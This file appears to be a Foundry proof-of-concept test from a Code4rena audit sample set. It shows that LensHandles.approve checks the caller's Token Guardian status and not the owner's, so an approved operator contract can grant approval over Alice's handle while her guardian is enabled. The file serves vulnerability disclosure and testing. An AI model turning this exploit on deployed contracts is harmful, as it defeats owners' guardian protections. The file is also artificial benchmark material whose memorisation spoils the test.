// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-07-lens__M8
// Bug: LensHandles.approve checks _hasTokenGuardianEnabled(msg.sender) instead of ownerOf(tokenId).
// Test: Shows that an approved-for-all operator can call approve() on Alice's handle even while Alice has Token Guardian enabled.
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2023-07-lens/M8_FollowNFT/LensHandles.sol";

contract OperatorContract {
    function callApprove(LensHandles handles, address to, uint256 tokenId) external {
        handles.approve(to, tokenId);
    }
}

contract LensHandles_poc is Test {
    LensHandles handles;
    OperatorContract operator;

    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    address hub = address(0x1234);
    uint256 constant COOLDOWN = 1 days;

    function setUp() public {
        handles = new LensHandles(address(this), hub, COOLDOWN);
        operator = new OperatorContract();
    }

    function test_approve_bypassesOwnerTokenGuardianViaOperator() public {
        // Mint a handle to Alice (EOA)
        uint256 tokenId = handles.mintHandle(alice, "alice");
        assertEq(handles.ownerOf(tokenId), alice);

        // Alice temporarily disables her token guardian, waits cooldown, and approves operator for all
        vm.startPrank(alice, alice);
        handles.DANGER__disableTokenGuardian();
        vm.warp(block.timestamp + COOLDOWN + 1);
        handles.setApprovalForAll(address(operator), true);

        // Alice re-enables her token guardian
        handles.enableTokenGuardian();
        vm.stopPrank();

        // Confirm Alice cannot approve directly while her guardian is enabled
        vm.prank(alice, alice);
        vm.expectRevert(HandlesErrors.GuardianEnabled.selector);
        handles.approve(bob, tokenId);

        // Operator (a contract, or EOA with guardian disabled) calls approve() on Alice's token
        // Because approve() checks _hasTokenGuardianEnabled(msg.sender) instead of ownerOf(tokenId), it succeeds!
        operator.callApprove(handles, bob, tokenId);

        assertEq(handles.getApproved(tokenId), bob);
    }
}
